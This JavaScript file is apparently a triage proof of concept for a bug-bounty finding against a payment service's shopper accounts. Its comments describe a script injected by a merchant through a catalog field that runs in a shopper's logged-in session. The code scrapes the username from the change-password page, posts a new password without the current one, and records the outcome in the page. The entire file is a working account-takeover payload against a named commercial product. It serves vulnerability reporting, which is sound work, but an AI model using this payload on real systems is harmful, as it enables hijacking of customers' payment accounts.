// Triage reproduction module for payroc finding 76ff35d9 (researcher mugalatoogin).
// Runs inside the SHOPPER's own authenticated BlueSnap account session, planted there by
// the merchant through the catalog contract-name. Sends nothing off-origin: it performs
// the account takeover against the product and writes the outcome back into this page.
const sid = (location.href.match(/sessionId=([^&#]+)/) || [])[1] || '';
const NEW = window.__MGNEWPW || 'MgTriage#Shp9z2026';
let user = '', step = '';
try {
  const r = await fetch('/jsp/account_change_password.jsp?sessionId=' + sid);
  const t = await r.text();
  user = (t.match(/name="username"[^>]*value="([^"]*)"/) || [])[1]
      || (t.match(/value="(\d{20,})"/) || [])[1] || '';
  step = 'read:' + r.status + '/' + t.length + ' hasCurrentPasswordField:' + /current[_ ]?password/i.test(t);
  const body = new URLSearchParams({submitAction: 'next', sessionId: sid,
                                    username: user, password: NEW, verifyPassword: NEW});
  const w = await fetch('/jsp/account_change_password.jsp', {
    method: 'POST', body,
    headers: {'Content-Type': 'application/x-www-form-urlencoded'}});
  step += ' write:' + w.status;
} catch (e) { step += ' ERR ' + e; }
const stamp = 'MGSHOPATO user=' + user + ' newpw=' + NEW + ' ' + step;
document.title = stamp;
document.body.setAttribute('data-mgato', stamp);
